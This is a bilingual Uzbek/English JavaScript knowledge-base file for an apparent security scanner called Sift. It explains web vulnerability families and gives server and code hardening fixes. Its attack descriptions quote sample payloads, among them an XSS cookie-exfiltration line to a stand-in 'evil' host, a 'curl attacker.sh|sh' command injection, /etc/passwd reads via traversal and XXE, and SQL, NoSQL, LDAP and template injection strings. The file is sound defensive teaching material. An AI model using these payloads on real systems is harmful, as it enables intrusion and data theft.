/* content.js - the knowledge base entries.
 *
 * One entry per vulnerability family Sift reports. `slug` is the deep-link
 * anchor: findings link to https://<kb>/#<slug>, so a slug must never be
 * renamed without updating internal/finding/kb.go.
 *
 * Text is bilingual; code is not translated.
 */

window.KB_ENTRIES = [
  {
    slug: 'missing-csp',
    severity: 'medium',
    title: { uz: 'Content-Security-Policy (CSP) yo‘q', en: 'Missing Content-Security-Policy' },
    attack: {
      uz: 'CSP bo‘lmasa, sahifaga qandaydir yo‘l bilan script tushsa, brauzer uni ishonchli kodday bajaradi. Xaker izoh maydoni, URL parametri yoki buzilgan CDN orqali <script> kiritadi → foydalanuvchining sessiya cookie’si o‘g‘irlanadi, forma ma’lumotlari yashirin saytga yuboriladi. CSP aynan shu “kutilmagan script”ni bloklaydi.',
      en: 'Without CSP, any script that reaches the page - through a comment field, a URL parameter or a compromised CDN - runs with full trust. The attacker steals the session cookie or exfiltrates form data. CSP blocks exactly that unexpected script.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header Content-Security-Policy "default-src \'self\'; script-src \'self\'; style-src \'self\'; img-src \'self\' data:; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'" always;' },
      { tool: 'caddy', code: 'header Content-Security-Policy "default-src \'self\'; script-src \'self\'; style-src \'self\'; img-src \'self\' data:; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'"' },
      { tool: 'apache', code: 'Header always set Content-Security-Policy "default-src \'self\'; script-src \'self\'; style-src \'self\'; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'"' },
      { tool: 'go', code: 'w.Header().Set("Content-Security-Policy", "default-src \'self\'; script-src \'self\'; object-src \'none\'; base-uri \'none\'; frame-ancestors \'none\'")' },
      { tool: 'node', code: "app.use(helmet.contentSecurityPolicy({ directives: { defaultSrc: [\"'self'\"], scriptSrc: [\"'self'\"], objectSrc: [\"'none'\"], baseUri: [\"'none'\"], frameAncestors: [\"'none'\"] } }));" }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'missing-hsts',
    severity: 'medium',
    title: { uz: 'Strict-Transport-Security (HSTS) yo‘q', en: 'Missing Strict-Transport-Security' },
    attack: {
      uz: 'Birinchi tashrif http orqali bo‘lsa, xaker Wi-Fi yoki DNS darajasida javobni o‘zgartirib, foydalanuvchini soxta http sahifasiga tushirishi mumkin (SSL-strip). HSTS brauzerga “bu domenga faqat https bilan kir” deb aytadi va bu hujumni to‘xtatadi.',
      en: 'On the first http visit an attacker on the network can rewrite the response and downgrade the user to a fake http page (SSL stripping). HSTS tells the browser to use https only for this domain, which closes that window.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;' },
      { tool: 'caddy', code: 'header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"' },
      { tool: 'apache', code: 'Header always set Strict-Transport-Security "max-age=63072000; includeSubDomains; preload"' },
      { tool: 'go', code: 'w.Header().Set("Strict-Transport-Security", "max-age=63072000; includeSubDomains; preload")' },
      { tool: 'node', code: 'app.use(helmet.hsts({ maxAge: 63072000, includeSubDomains: true, preload: true }));' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'clickjacking',
    severity: 'medium',
    title: { uz: 'Clickjacking (X-Frame-Options / frame-ancestors yo‘q)', en: 'Clickjacking (missing X-Frame-Options)' },
    attack: {
      uz: 'Xaker sizning saytingizni ko‘rinmas iframe ichida ochib, ustiga “Sovg‘a olish” tugmasini chizadi. Foydalanuvchi ko‘rgan tugmani bosadi, aslida esa ostidagi “Parolni o‘zgartirish” yoki “To‘lovni tasdiqlash” tugmasi bosiladi.',
      en: 'The attacker frames your site invisibly and draws a decoy button on top. The user clicks the decoy, but the click lands on the real "change password" or "confirm payment" control underneath.'
    },
    fix: [
      { tool: 'nginx', code: 'add_header X-Frame-Options "DENY" always;\nadd_header Content-Security-Policy "frame-ancestors \'none\'" always;' },
      { tool: 'caddy', code: 'header X-Frame-Options "DENY"\nheader Content-Security-Policy "frame-ancestors \'none\'"' },
      { tool: 'apache', code: 'Header always set X-Frame-Options "DENY"\nHeader always set Content-Security-Policy "frame-ancestors \'none\'"' },
      { tool: 'go', code: 'w.Header().Set("X-Frame-Options", "DENY")\nw.Header().Set("Content-Security-Policy", "frame-ancestors \'none\'")' },
      { tool: 'node', code: 'app.use(helmet.frameguard({ action: \'deny\' }));' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'weak-tls',
    severity: 'high',
    title: { uz: 'Zaif TLS versiyasi yoki shifrlar', en: 'Weak TLS versions or ciphers' },
    attack: {
      uz: 'TLS 1.0/1.1, RC4, 3DES yoki eksport shifrlari ma’lum hujumlarga ochiq (BEAST, POODLE, Sweet32). Tarmoqdagi xaker shifrlangan trafikni ushlab, uni ochishga urinadi yoki downgrade qilib ochiq matnga tushiradi. Sertifikat muddati o‘tgan bo‘lsa, brauzer ogohlantiradi, lekin ilova davom etishi mumkin.',
      en: 'TLS 1.0/1.1, RC4, 3DES and export ciphers are exposed to known attacks (BEAST, POODLE, Sweet32). An on-path attacker records the traffic and tries to decrypt or downgrade it. An expired certificate only warns the browser; apps may keep going.'
    },
    fix: [
      { tool: 'nginx', code: 'ssl_protocols TLSv1.2 TLSv1.3;\nssl_prefer_server_ciphers off;\nssl_ciphers "ECDHE+AESGCM:ECDHE+CHACHA20";\nssl_session_timeout 1d;' },
      { tool: 'caddy', code: 'tls {\n  protocols tls1.2 tls1.3\n}' },
      { tool: 'apache', code: 'SSLProtocol -all +TLSv1.2 +TLSv1.3\nSSLCipherSuite ECDHE+AESGCM:ECDHE+CHACHA20\nSSLHonorCipherOrder off' },
      { tool: 'go', code: 'srv := &http.Server{Addr: ":443", TLSConfig: &tls.Config{MinVersion: tls.VersionTLS12}}' },
      { tool: 'node', code: 'const https = require(\'https\');\nhttps.createServer({ minVersion: \'TLSv1.2\', key, cert }, app);' }
    ],
    verify: 'sift sslscan https://example.com'
  },
  {
    slug: 'cors',
    severity: 'high',
    title: { uz: 'CORS noto‘g‘ri sozlangan', en: 'CORS misconfiguration' },
    attack: {
      uz: 'Server `Access-Control-Allow-Origin: *` yoki `Origin`ni so‘zsiz qaytarsa, xakerning saytidagi script sizning domeningiz API’siga brauzer orqali murojaat qilib, cookie bilan autentifikatsiya qilingan javoblarni o‘qib oladi. `Allow-Credentials: true` bilan bu ayniqsa xavfli.',
      en: 'If the server reflects any Origin (or allows *) together with credentials, a script on the attacker\'s site can call your API through the victim\'s browser and read authenticated responses.'
    },
    fix: [
      { tool: 'nginx', code: 'set $cors "";\nif ($http_origin ~* "^https://(app|www)\\.example\\.com$") { set $cors $http_origin; }\nadd_header Access-Control-Allow-Origin $cors always;\nadd_header Vary Origin always;' },
      { tool: 'caddy', code: '@cors header Origin https://app.example.com\nheader @cors Access-Control-Allow-Origin "https://app.example.com"\nheader Vary Origin' },
      { tool: 'apache', code: 'SetEnvIf Origin "^https://app\\.example\\.com$" CORS=$0\nHeader always set Access-Control-Allow-Origin "%{CORS}e" env=CORS\nHeader always set Vary Origin' },
      { tool: 'go', code: 'allowed := map[string]bool{"https://app.example.com": true}\nif o := r.Header.Get("Origin"); allowed[o] {\n  w.Header().Set("Access-Control-Allow-Origin", o)\n  w.Header().Set("Vary", "Origin")\n}' },
      { tool: 'node', code: 'app.use(cors({ origin: [\'https://app.example.com\'], credentials: true }));' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'exposed-env-git',
    severity: 'critical',
    title: { uz: 'Ochiq .env yoki .git fayllari', en: 'Exposed .env or .git' },
    attack: {
      uz: 'Xaker `/.env`, `/.git/config` kabi standart yo‘llarni skanerlaydi. `.env`dan API kalitlar, DB parollari, JWT secret chiqadi; `.git`dan butun manba kod va eski commitlardagi sirlar tiklanadi. Bu to‘g‘ridan-to‘g‘ri tizimni egallashga olib keladi.',
      en: 'The attacker probes well-known paths. .env leaks API keys, database passwords and JWT secrets; .git exposes the whole source history including old secrets. Either can lead to full takeover.'
    },
    fix: [
      { tool: 'nginx', code: 'location ~ /\\.(env|git|htaccess|svn) { deny all; return 404; }\nlocation ~* \\.(pem|key|p12)$ { deny all; return 404; }' },
      { tool: 'caddy', code: '@sensitive path /.env /.git/*\nrespond @sensitive 404' },
      { tool: 'apache', code: '<FilesMatch "^\\.(env|git|htaccess|svn)">\n  Require all denied\n</FilesMatch>' },
      { tool: 'go', code: '// Never serve the project root: embed only the built assets.\n//go:embed public/*\nvar public embed.FS\nhttp.Handle("/", http.FileServer(http.FS(sub)))' },
      { tool: 'node', code: "app.use((req, res, next) => {\n  if (/\\/(\\.env|\\.git|\\..+)$/.test(req.path)) return res.status(404).end();\n  next();\n});" }
    ],
    verify: 'sift dirbust https://example.com'
  },
  {
    slug: 'sql-injection',
    severity: 'critical',
    title: { uz: 'SQL in’ektsiyasi (SQLi)', en: 'SQL injection' },
    attack: {
      uz: 'Xaker `?id=1\' OR \'1\'=\'1` kabi qiymat yuboradi. Kod bu qiymatni so‘rovga ulasa, xaker butun bazani o‘qiy oladi (`UNION SELECT`), parol hash’larini chiqaradi yoki `DROP TABLE` bilan ma’lumotni o‘chiradi. Ba’zi holatlarda `xp_cmdshell` orqali buyruq ham bajariladi.',
      en: 'The attacker sends a value like ?id=1\' OR \'1\'=\'1. If the code concatenates it into a query, they can read the whole database (UNION SELECT), dump password hashes or destroy data. Some stacks even allow command execution.'
    },
    fix: [
      { tool: 'go', code: '// Parameterised query: the driver sends the value separately.\nrow := db.QueryRow("SELECT email FROM users WHERE id = ?", id)' },
      { tool: 'node', code: '// Parameterised query, never string concatenation.\nconst row = await pool.query(\'SELECT email FROM users WHERE id = $1\', [id]);' },
      { tool: 'nginx', code: '# Defence in depth only - it cannot fix an injection in the app.\nlocation / { limit_req zone=api burst=20 nodelay; }' },
      { tool: 'caddy', code: '# Defence in depth only - the real fix is a parameterised query.\nheader X-Content-Type-Options "nosniff"' },
      { tool: 'apache', code: '# Defence in depth only - the real fix is a parameterised query.\nHeader always set X-Content-Type-Options "nosniff"' }
    ],
    verify: 'sift fuzz https://example.com/item?id=1'
  },
  {
    slug: 'xss',
    severity: 'high',
    title: { uz: 'Cross-site scripting (XSS)', en: 'Cross-site scripting (XSS)' },
    attack: {
      uz: 'Xaker `<img src=x onerror=fetch(\'//evil/\'+document.cookie)>` yuboradi. Sayt uni ekranga chiqarsa, brauzer scriptni bajaradi: session cookie o‘g‘irlanadi, klaviatura bosishlari kuzatiladi, foydalanuvchi nomidan so‘rovlar yuboriladi. Saqlangan XSS bo‘lsa, har bir tashrif buyuruvchiga ta’sir qiladi.',
      en: 'The attacker submits a payload such as <img src=x onerror=...>. If the page renders it as HTML, the browser runs it: cookies are stolen, keystrokes logged, requests sent as the victim. Stored XSS hits every visitor.'
    },
    fix: [
      { tool: 'go', code: '// Escape at output; html/template does it automatically.\ntmpl := template.Must(template.New("p").Parse(`<p>{{.Comment}}</p>`))\ntmpl.Execute(w, data)' },
      { tool: 'node', code: '// Escape on output; never build HTML by concatenation.\nres.send(`<p>${escapeHtml(comment)}</p>`);' },
      { tool: 'nginx', code: 'add_header Content-Security-Policy "script-src \'self\'; object-src \'none\'" always;\nadd_header X-Content-Type-Options "nosniff" always;' },
      { tool: 'caddy', code: 'header Content-Security-Policy "script-src \'self\'; object-src \'none\'"\nheader X-Content-Type-Options "nosniff"' },
      { tool: 'apache', code: 'Header always set Content-Security-Policy "script-src \'self\'; object-src \'none\'"\nHeader always set X-Content-Type-Options "nosniff"' }
    ],
    verify: 'sift fuzz https://example.com/search?q=test'
  },
  {
    slug: 'jwt',
    severity: 'high',
    title: { uz: 'JWT zaifliklari', en: 'JWT weaknesses' },
    attack: {
      uz: 'Xaker `alg:none` qilib imzoni olib tashlaydi, `HS256`ga o‘tib ochiq kalitni HMAC secret sifatida ishlatadi, yoki zaif secretni brute-force qiladi. Natijada token ichidagi `role:admin`ni o‘zgartirib, boshqa foydalanuvchi (yoki admin) sifatida kiradi. Muddati cheklanmagan token abadiy ishlaydi.',
      en: 'The attacker strips the signature (alg:none), switches HS256 to HMAC over the public key, or brute-forces a weak secret, then edits role:admin inside the token and acts as another user. Tokens without expiry live forever.'
    },
    fix: [
      { tool: 'go', code: 'tok, err := jwt.Parse(tokenStr, func(t *jwt.Token) (any, error) {\n  if _, ok := t.Method.(*jwt.SigningMethodHMAC); !ok { return nil, fmt.Errorf("unexpected alg") }\n  return secret, nil\n}, jwt.WithValidMethods([]string{"HS256"}), jwt.WithExpirationRequired())' },
      { tool: 'node', code: "jwt.verify(token, secret, { algorithms: ['HS256'], complete: false });" },
      { tool: 'nginx', code: 'add_header Content-Security-Policy "script-src \'self\'" always;\n# Cookies that carry tokens must be HttpOnly and Secure.\nproxy_cookie_path / "/; HttpOnly; Secure; SameSite=Lax";' },
      { tool: 'caddy', code: 'header Set-Cookie "session=...; HttpOnly; Secure; SameSite=Lax"' },
      { tool: 'apache', code: 'Header always edit Set-Cookie (.*) "$1; HttpOnly; Secure; SameSite=Lax"' }
    ],
    verify: 'sift jwt eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4ifQ.signature'
  },
  {
    slug: 'open-ports',
    severity: 'high',
    title: { uz: 'Ochiq portlar va ortiqcha xizmatlar', en: 'Open ports and unnecessary services' },
    attack: {
      uz: 'Xaker port skanerlaydi va ochiq 22, 3306, 6379, 9200, 2375 kabi xizmatlarni topadi. Parolsiz Redis yoki Elasticsearch orqali ma’lumot o‘qiladi, Docker API orqali konteyner egallanadi, eski SSH versiyasi esa zaiflikdan foydalaniladi. Har bir ochiq port hujum maydonini kengaytiradi.',
      en: 'A port scan reveals 22, 3306, 6379, 9200, 2375 and friends. An unauthenticated Redis or Elasticsearch leaks data, the Docker API gives a container shell, an old SSH version is exploited. Every open port widens the attack surface.'
    },
    fix: [
      { tool: 'nginx', code: '# Terminate TLS and proxy only what is needed.\nserver {\n  listen 443 ssl;\n  location /api/ { proxy_pass http://127.0.0.1:8081; }\n}' },
      { tool: 'caddy', code: 'example.com {\n  reverse_proxy 127.0.0.1:8081\n}' },
      { tool: 'apache', code: '<VirtualHost *:443>\n  SSLEngine on\n  ProxyPass "/api/" "http://127.0.0.1:8081/"\n</VirtualHost>' },
      { tool: 'go', code: '// Bind services to loopback when they sit behind a proxy.\nhttp.ListenAndServe("127.0.0.1:8081", mux)' },
      { tool: 'node', code: '// Bind to loopback behind the reverse proxy.\napp.listen(8081, \'127.0.0.1\');' }
    ],
    verify: 'sift portscan example.com'
  },
  {
    slug: 'rate-limit',
    severity: 'medium',
    title: { uz: 'Rate limit yo‘q (DDoS / resurslarni tugatish)', en: 'No rate limiting (DDoS / resource exhaustion)' },
    attack: {
      uz: 'Xaker bitta endpointga sekundiga minglab so‘rov yuboradi (yoki parolni brute-force qiladi). CPU, DB ulanishlari, xotira tugaydi va haqiqiy foydalanuvchilar uchun sayt yotadi. Login endpointida rate limit bo‘lmasa, parollar ham cheksiz sinab ko‘riladi.',
      en: 'The attacker floods one endpoint (or brute-forces a login). CPU, database connections and memory run out and the site goes down for real users. Without a login limit, passwords are also guessed without bound.'
    },
    fix: [
      { tool: 'nginx', code: 'limit_req_zone $binary_remote_addr zone=api:10m rate=10r/s;\nserver {\n  location /api/ { limit_req zone=api burst=20 nodelay; }\n  location /login { limit_req zone=api burst=5 nodelay; }\n}' },
      { tool: 'caddy', code: 'rate_limit {\n  zone api {\n    key {remote_host}\n    events 100\n    window 1m\n  }\n}' },
      { tool: 'apache', code: 'LoadModule ratelimit_module modules/mod_ratelimit.so\n<Location "/login">\n  SetOutputFilter RATE_LIMIT\n  SetEnv rate-limit 5\n</Location>' },
      { tool: 'go', code: 'lim := rate.NewLimiter(rate.Limit(10), 20)\nhttp.HandleFunc("/api/", func(w http.ResponseWriter, r *http.Request) {\n  if !lim.Allow() { http.Error(w, "too many requests", 429); return }\n})' },
      { tool: 'node', code: "app.use('/api', rateLimit({ windowMs: 60000, max: 100 }));" }
    ],
    verify: 'sift run --url https://example.com --users 200 --duration 30'
  },
  {
    slug: 'broken-access-control',
    severity: 'high',
    title: { uz: 'Buzilgan ruxsat nazorati (IDOR)', en: 'Broken access control (IDOR)' },
    attack: {
      uz: 'Foydalanuvchi URL yoki so‘rovdagi ID’ni o‘zgartirib (masalan /invoice/1001 → /invoice/1002) boshqa odamning ma’lumotini ochadi. Server “bu obyekt shu foydalanuvchiga tegishlimi?” deb tekshirmasa, autentifikatsiya ham yordam bermaydi.',
      en: 'Changing an id in the URL or request body (/invoice/1001 → /invoice/1002) lets a user open someone else’s data. If the server never asks “does this object belong to this user?”, authentication alone does not help.'
    },
    fix: [
      { tool: 'go', code: '// every object access checks ownership, not just login\nif obj.OwnerID != session.UserID && !session.IsAdmin {\n	http.Error(w, "forbidden", http.StatusForbidden)\n	return\n}' },
      { tool: 'django', code: '@login_required\ndef invoice(request, pk):\n    inv = get_object_or_404(Invoice, pk=pk, user=request.user)  # scoped query\n    return render(request, \'invoice.html\', {\'inv\': inv})' },
      { tool: 'node', code: '// scope the query to the caller instead of fetching then checking\nconst doc = await Invoice.findOne({ _id: req.params.id, ownerId: req.user.id });\nif (!doc) return res.sendStatus(404);' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'csrf',
    severity: 'high',
    title: { uz: 'CSRF (Cross-Site Request Forgery)', en: 'CSRF (Cross-Site Request Forgery)' },
    attack: {
      uz: 'Foydalanuvchi saytga kirgan holatda xaker boshqa saytda yashirin forma yoki rasmni ochadi va brauzer foydalanuvchining cookie’si bilan pul o‘tkazish, parolni almashtirish yoki emailni o‘zgartirish so‘rovini avtomatik yuboradi. Foydalanuvchi hech narsa bosmasa ham amal bajariladi.',
      en: 'While the user is signed in, the attacker opens a hidden form or image on another site and the browser sends a state-changing request (transfer, password change, email change) with the user’s cookie. The action happens even though the user clicked nothing.'
    },
    fix: [
      { tool: 'node', code: 'app.use(session({ cookie: { sameSite: \'lax\', httpOnly: true, secure: true } }));\napp.use(lusca.csrf());          // validates a per-session token\napp.use((req, res, next) => { res.locals.csrf = req.csrfToken(); next(); });' },
      { tool: 'go', code: '// github.com/gorilla/csrf\nhttp.ListenAndServe(":8080", csrf.Protect(key, csrf.Secure(true))(mux))' },
      { tool: 'django', code: 'MIDDLEWARE = [\'django.middleware.csrf.CsrfViewMiddleware\', ...]\n{# in the template #}\n<form method="post">{% csrf_token %} ... </form>' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'ssrf',
    severity: 'high',
    title: { uz: 'SSRF (Server-Side Request Forgery)', en: 'SSRF (Server-Side Request Forgery)' },
    attack: {
      uz: 'Xaker serverga “bu URL’ni yuklab ber” deydi va serverga http://127.0.0.1/admin yoki http://169.254.169.254 (bulut metadata, tokenlar) kabi ichki manzillarni ochirtiradi. Firewall tashqaridan yopiq bo‘lsa ham, so‘rov serverning ichidan ketadi.',
      en: 'The attacker makes the server fetch a URL they choose: http://127.0.0.1/admin or http://169.254.169.254 (cloud metadata with credentials). Even when the firewall blocks the outside, the request leaves from inside the server.'
    },
    fix: [
      { tool: 'go', code: 'u, err := url.Parse(raw)\nif err != nil || u.Scheme != "https" || !allowedHosts[u.Hostname()] {\n	return errBlocked\n}\n// also resolve and reject loopback/private/link-local IPs before dialing\nresp, err := http.Get(u.String())' },
      { tool: 'node', code: 'const u = new URL(req.query.url);\nif (u.protocol !== \'https:\' || !allowlist.has(u.hostname)) throw new Error(\'blocked\');\nconst r = await fetch(u);' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'xxe',
    severity: 'high',
    title: { uz: 'XXE (XML External Entity)', en: 'XXE (XML External Entity)' },
    attack: {
      uz: 'XML parser tashqi entity’larni ochsa, xaker DOCTYPE ichida fayl tizimidan fayl yoki ichki URL o‘qib javobga chiqaradi: <!ENTITY xxe SYSTEM "file:///etc/passwd">. Ba’zi hollarda bu SSRF yoki “billion laughs” DoS’ga ham aylanadi.',
      en: 'When the XML parser resolves external entities, a DOCTYPE such as <!ENTITY xxe SYSTEM "file:///etc/passwd"> reads local files or internal URLs into the response. It can escalate to SSRF or a billion-laughs DoS.'
    },
    fix: [
      { tool: 'java', code: 'DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();\nf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);\nf.setFeature("http://xml.org/sax/features/external-general-entities", false);\nf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);' },
      { tool: 'python', code: 'from defusedxml import ElementTree as ET\nroot = ET.fromstring(data)  # refuses DTDs, entities and huge expansion' },
      { tool: 'node', code: '// fast-xml-parser: entities off, DTD handling limited\nconst parser = new XMLParser({ processEntities: false, allowDtd: false });' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'command-injection',
    severity: 'critical',
    title: { uz: 'Buyruq inyeksiyasi (OS command injection)', en: 'OS command injection' },
    attack: {
      uz: 'Kiritilgan qiymat shell buyrug‘iga qo‘shilsa, xaker ; cat /etc/passwd yoki $(curl attacker.sh|sh) orqali serverda ixtiyoriy buyruq bajaradi. Bu odatda to‘liq server egallashga olib boradi.',
      en: 'When user input is concatenated into a shell command, the attacker runs anything on the server with ; cat /etc/passwd or $(curl attacker.sh|sh). This usually means full server compromise.'
    },
    fix: [
      { tool: 'go', code: '// no shell: argv is passed as separate arguments\ncmd := exec.Command("pngquant", "--quality", q, inputPath)\nout, err := cmd.Output()' },
      { tool: 'node', code: '// execFile passes argv without a shell; exec() does not\nexecFile(\'convert\', [inputPath, outputPath], (err, out) => { ... });' },
      { tool: 'python', code: 'subprocess.run([\'convert\', in_path, out_path], check=True)  # never shell=True with input' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'path-traversal',
    severity: 'high',
    title: { uz: 'Yo‘l traversali (Path traversal)', en: 'Path traversal' },
    attack: {
      uz: 'Fayl nomidagi ../../ orqali xaker veb ildizidan chiqib ixtiyoriy faylni o‘qiydi: ?file=../../../../etc/passwd. Tashqi fayl yuklash bo‘lsa, bu yozishga aylanib RCE’ga olib borishi mumkin.',
      en: 'Through ../ in a file name the attacker escapes the web root and reads arbitrary files: ?file=../../../../etc/passwd. With an upload it can become a write and then code execution.'
    },
    fix: [
      { tool: 'go', code: 'full := filepath.Join(base, filepath.Clean("/"+name))\nif !strings.HasPrefix(full, base+string(os.PathSeparator)) {\n	return errBadPath\n}\nhttp.ServeFile(w, r, full)' },
      { tool: 'node', code: 'const full = path.resolve(base, \'.\' + req.path);\nif (!full.startsWith(base + path.sep)) return res.sendStatus(400);\nres.sendFile(full);' },
      { tool: 'nginx', code: 'location /files/ {\n    alias /srv/data/;\n    try_files $uri =404;   # no fallback that proxies the raw name\n}' }
    ],
    verify: 'sift dirbust https://example.com'
  },
  {
    slug: 'file-upload',
    severity: 'high',
    title: { uz: 'Cheklanmagan fayl yuklash', en: 'Unrestricted file upload' },
    attack: {
      uz: 'Server yuklangan faylning turini va nomini tekshirmasa, xaker .php yoki .jsp yuklab, keyin uni ochib serverda kod bajaradi. Original nomdagi ../ orqali faylni boshqa joyga ham yozish mumkin.',
      en: 'If the server trusts the uploaded file’s type and name, the attacker uploads a .php or .jsp, opens it, and executes code on the server. A ../ in the original name can also write outside the upload directory.'
    },
    fix: [
      { tool: 'go', code: 'head := make([]byte, 512)\n_, _ = r.Body.Read(head)\nif ct := http.DetectContentType(head); ct != "image/png" && ct != "image/jpeg" {\n	return errBadType\n}\nname := uuid.NewString() + ".png" // never the client-supplied name\n// store outside the web root; serve through a handler that sets the type' },
      { tool: 'php', code: '$mime = (new finfo(FILEINFO_MIME_TYPE))->file($_FILES[\'f\'][\'tmp_name\']);\nif (!in_array($mime, [\'image/png\',\'image/jpeg\'], true)) { http_response_code(400); exit; }\nmove_uploaded_file($_FILES[\'f\'][\'tmp_name\'], \'/var/uploads/\'.bin2hex(random_bytes(16)));' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'ssti',
    severity: 'critical',
    title: { uz: 'Server-side template injection (SSTI)', en: 'Server-side template injection (SSTI)' },
    attack: {
      uz: 'Foydalanuvchi matni shablon sifatida bajarilsa, {{7*7}} → 49 bo‘lishi bilan bu tasdiqlanadi, keyin {{config}} yoki Python’da {{\'\'.__class__.__mro__...}} orqali serverdagi ma’lumot va kodga yetish mumkin. Ko‘pincha RCE bilan tugaydi.',
      en: 'If user text is compiled as a template, {{7*7}} → 49 confirms it; then {{config}} or, in Python, {{\'\'.__class__.__mro__...}} reaches server data and code. It often ends in RCE.'
    },
    fix: [
      { tool: 'go', code: 'tmpl, err := template.New("t").Parse(fixedTemplate) // input is data, never the template\ntmpl.Execute(w, map[string]string{"name": userInput})' },
      { tool: 'python', code: 'from jinja2.sandbox import SandboxedEnvironment\nenv = SandboxedEnvironment()\nenv.from_string(FIXED_TEMPLATE).render(name=user_input)' },
      { tool: 'node', code: '// never ejs.render(userInput); render a fixed file with locals\nres.render(\'page\', { name: userInput });' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'nosql-injection',
    severity: 'high',
    title: { uz: 'NoSQL inyeksiyasi', en: 'NoSQL injection' },
    attack: {
      uz: 'JSON tanasi to‘g‘ridan-to‘g‘ri Mongo so‘roviga tushsa, xaker {"password":{"$ne":null}} yuborib login tekshiruvini chetlab o‘tadi yoki $where bilan server tomonda ifoda bajaradi.',
      en: 'If a JSON body flows straight into a Mongo query, {"password":{"$ne":null}} bypasses the login check, and $where can execute an expression on the server.'
    },
    fix: [
      { tool: 'node', code: '// validate types first: an object where a string is expected is the attack\nif (typeof req.body.email !== \'string\' || typeof req.body.password !== \'string\') return res.sendStatus(400);\nconst user = await User.findOne({ email: req.body.email });' },
      { tool: 'go', code: 'filter := bson.M{"email": email} // typed, never the raw body\nvar u User\nerr := coll.FindOne(ctx, filter).Decode(&u)\nif err != nil || bcrypt.CompareHashAndPassword(u.Hash, []byte(pw)) != nil {\n	return errBadLogin\n}' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'ldap-injection',
    severity: 'high',
    title: { uz: 'LDAP inyeksiyasi', en: 'LDAP injection' },
    attack: {
      uz: 'Filtrga kiritilgan qiymat escape qilinmasa, xaker *)(uid=*))(|(uid=* kabi payload bilan filtr mantiqini o‘zgartirib, autentifikatsiyani chetlab o‘tadi yoki katalogdan ortiqcha yozuvlarni oladi.',
      en: 'Unescaped input in a filter lets *)(uid=*))(|(uid=* change the filter logic, bypassing authentication or returning far more directory entries than intended.'
    },
    fix: [
      { tool: 'go', code: 'esc := ldap.EscapeFilter(uid)\nfilter := "(uid=" + esc + ")"' },
      { tool: 'php', code: '$uid = ldap_escape($_GET[\'uid\'], \'\', LDAP_ESCAPE_FILTER);\n$sr = ldap_search($ds, $dn, "(uid=$uid)");' },
      { tool: 'java', code: 'String filter = "(uid=" + LdapEncoder.filterEncode(uid) + ")"; // spring-ldap' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'xpath-injection',
    severity: 'high',
    title: { uz: 'XPath inyeksiyasi', en: 'XPath injection' },
    attack: {
      uz: 'Foydalanuvchi qiymati XPath ifodasiga to‘g‘ridan-to‘g‘ri qo‘shilsa, xaker \' or \'1\'=\'1 kabi payload bilan shartni doim rost qilib autentifikatsiyani chetlab o‘tadi yoki XML hujjatning boshqa tugunlarini (masalan, parol hash‘larini) o‘qiydi.',
      en: 'When input is concatenated into an XPath expression, \' or \'1\'=\'1 makes the condition always true - bypassing authentication or reading other nodes of the XML document (such as password hashes).'
    },
    fix: [
      { tool: 'java', code: 'XPathExpression expr = xpath.compile("//user[name/text()=$n and password/text()=$p]");\nNodeList r = (NodeList) expr.evaluate(doc, XPathConstants.NODESET);' },
      { tool: 'python', code: "tree.xpath('//user[name/text()=$n]', n=name)  # lxml: variables, not concatenation" },
      { tool: 'go', code: '// avoid XPath over user input: decode typed XML and compare in Go\nvar u struct {\n\tName string `xml:"name"`\n}\nif u.Name != want { return errDenied }' }
    ],
    verify: 'sift pentest https://example.com --active'
  },
  {
    slug: 'session-management',
    severity: 'high',
    title: { uz: 'Sessiya boshqaruvidagi xatolar', en: 'Session management flaws' },
    attack: {
      uz: 'Login’dan keyin sessiya ID yangilanmasa (session fixation), xaker oldindan bergan ID bilan foydalanuvchi sessiyasini egallaydi. Uzoq muddatli, chiqishda bekor qilinmaydigan tokenlar ham o‘g‘irlanganda abadiy ishlaydi.',
      en: 'If the session id is not rotated at login (session fixation), the attacker’s pre-set id becomes the victim’s session. Long-lived tokens that are not revoked on logout keep working forever once stolen.'
    },
    fix: [
      { tool: 'go', code: '// rotate the id on login, not just set the user\nsess, _ := store.New(r, "sid")\n_ = sess.RenewToken(r.Context())\nsess.Values["uid"] = user.ID\n_ = sess.Save(r, w)' },
      { tool: 'node', code: 'app.use(session({\n  name: \'__Host-sid\', secret: process.env.SECRET,\n  resave: false, saveUninitialized: false,\n  cookie: { httpOnly: true, secure: true, sameSite: \'lax\', maxAge: 3600000 },\n}));' },
      { tool: 'django', code: 'SESSION_COOKIE_SECURE = True\nSESSION_COOKIE_HTTPONLY = True\nSESSION_COOKIE_AGE = 3600\nSESSION_EXPIRE_AT_BROWSER_CLOSE = True' }
    ],
    verify: 'sift pentest https://example.com --passive'
  },
  {
    slug: 'cookie-flags',
    severity: 'medium',
    title: { uz: 'Cookie flag’lari yo‘q (HttpOnly / Secure / SameSite)', en: 'Missing cookie flags (HttpOnly / Secure / SameSite)' },
    attack: {
